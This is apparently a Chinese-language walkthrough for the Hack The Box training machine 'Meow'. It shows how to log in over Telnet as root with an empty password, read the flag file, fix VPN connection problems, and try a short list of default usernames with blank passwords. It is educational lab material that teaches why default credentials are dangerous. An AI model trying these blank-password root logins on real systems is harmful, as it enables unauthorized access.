# HTB Meow 手动攻击指南

## 🚨 当前情况

自动化脚本无法连接到目标，建议使用手动方法。

## ✅ 快速解决方案

### 方法1: 使用Windows Telnet客户端（推荐）

#### 步骤1: 启用Telnet客户端

以**管理员身份**打开PowerShell或CMD，运行:

```cmd
dism /online /Enable-Feature /FeatureName:TelnetClient
```

或者通过图形界面:
1. 打开"控制面板"
2. 选择"程序和功能"
3. 点击"启用或关闭Windows功能"
4. 勾选"Telnet客户端"
5. 点击"确定"

#### 步骤2: 连接到目标

```cmd
telnet 10.129.98.72 23
```

#### 步骤3: 登录

当看到登录提示时:
- **用户名**: `root`
- **密码**: 直接按**回车**（空密码）

#### 步骤4: 获取Flag

登录成功后，运行:

```bash
whoami
# 应该显示: root

ls -la
# 查看当前目录文件

cat flag.txt
# 显示flag内容
```

#### 步骤5: 提交Flag

1. 复制flag内容
2. 访问 HTB网站
3. 在Meow机器页面提交flag
4. 完成！🎉

---

### 方法2: 使用PuTTY（更稳定）

#### 下载PuTTY

访问: https://www.putty.org/
下载并安装PuTTY

#### 配置连接

1. 打开PuTTY
2. 在"Host Name"输入: `10.129.98.72`
3. 在"Port"输入: `23`
4. 在"Connection type"选择: `Telnet`
5. 点击"Open"

#### 登录

- **用户名**: `root`
- **密码**: 直接按**回车**

#### 获取Flag

```bash
cat flag.txt
```

---

### 方法3: 使用Linux/WSL

如果你有WSL或Linux环境:

```bash
telnet 10.129.98.72 23
```

登录:
- 用户名: `root`
- 密码: (直接按回车)

获取flag:
```bash
cat flag.txt
```

---

## 🔧 故障排除

### 问题1: "telnet不是内部或外部命令"

**原因**: Telnet客户端未启用

**解决**: 按照"方法1 步骤1"启用Telnet客户端

### 问题2: 连接超时或拒绝

**可能原因**:
1. HTB机器未启动
2. OpenVPN未连接
3. 机器已过期

**解决步骤**:

#### A. 检查HTB机器状态

1. 访问 https://app.hackthebox.com
2. 进入 "Starting Point"
3. 找到 "Meow" 机器
4. 检查状态:
   - 如果显示"Inactive"，点击"Spawn Machine"
   - 等待1-2分钟让机器启动

#### B. 检查OpenVPN连接

```cmd
# 检查OpenVPN进程
tasklist | findstr openvpn

# 检查VPN接口
ipconfig | findstr "10.10"
```

如果没有输出，说明OpenVPN未连接:
1. 打开OpenVPN GUI
2. 右键点击系统托盘图标
3. 选择你的HTB配置文件
4. 点击"Connect"
5. 等待连接成功（图标变绿）

#### C. 测试连通性

```cmd
ping 10.129.98.72
```

应该看到回复，TTL约为63。

### 问题3: 登录失败

**尝试这些用户名**（都用空密码）:

1. `root` ⭐ (最可能)
2. `admin`
3. `user`
4. `guest`
5. `meow`

### 问题4: Clash VPN干扰

如果你同时运行Clash VPN:

**临时解决**:
1. 关闭Clash
2. 保持OpenVPN运行
3. 尝试连接

**永久解决**:
在Clash配置中添加规则，跳过HTB网段:
```yaml
rules:
  - IP-CIDR,10.10.0.0/16,DIRECT
  - IP-CIDR,10.129.0.0/16,DIRECT
```

---

## 📝 预期结果

### 成功登录后

```
Welcome to Ubuntu 20.04.2 LTS (GNU/Linux 5.4.0-77-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

  System information as of Tue 20 Jan 2026 12:00:00 PM UTC

  System load:  0.0               Processes:             95
  Usage of /:   41.2% of 6.53GB   Users logged in:       0
  Memory usage: 36%               IPv4 address for eth0: 10.129.98.72
  Swap usage:   0%

0 updates can be applied immediately.

Last login: Tue Jan 20 11:00:00 2026 from 10.10.14.2
root@meow:~#
```

### 获取Flag

```bash
root@meow:~# cat flag.txt
b40abdfe23665f766f9c61ecba8a4c19
```

（注意: 实际flag会不同）

---

## 🎓 学习要点

### 为什么这个机器这么简单？

Meow是HTB Starting Point的第一个机器，设计目的是:
1. 教你如何连接HTB VPN
2. 学习基础的端口扫描
3. 了解Telnet协议
4. 理解空密码的危险性

### 真实世界的教训

1. **永远不要使用空密码**
2. **Telnet是不安全的**（明文传输）
3. **应该使用SSH代替Telnet**
4. **默认凭据是常见的安全问题**

### 下一步学习

完成Meow后，继续Starting Point的其他机器:
- Fawn (FTP)
- Dancing (SMB)
- Redeemer (Redis)
- 等等...

---

## 🚀 快速命令参考

### 启用Telnet
```cmd
dism /online /Enable-Feature /FeatureName:TelnetClient
```

### 连接
```cmd
telnet 10.129.98.72 23
```

### 登录
```
用户名: root
密码: (回车)
```

### 获取Flag
```bash
cat flag.txt
```

### 退出Telnet
```
Ctrl + ]
quit
```

---

## 📞 还需要帮助？

### 检查清单

- [ ] HTB机器已启动（在网站上检查）
- [ ] OpenVPN已连接（图标为绿色）
- [ ] 可以ping通目标（ping 10.129.98.72）
- [ ] Telnet客户端已启用
- [ ] 尝试了用户名"root"和空密码

### 获取更多帮助

1. **HTB论坛**: https://forum.hackthebox.com
2. **HTB Discord**: 加入官方Discord服务器
3. **官方Walkthrough**: 在HTB网站上查看Meow的官方教程

---

**记住**: 这是学习环境，享受过程！🎯

**重要**: 只攻击HTB提供的机器，不要攻击其他系统！
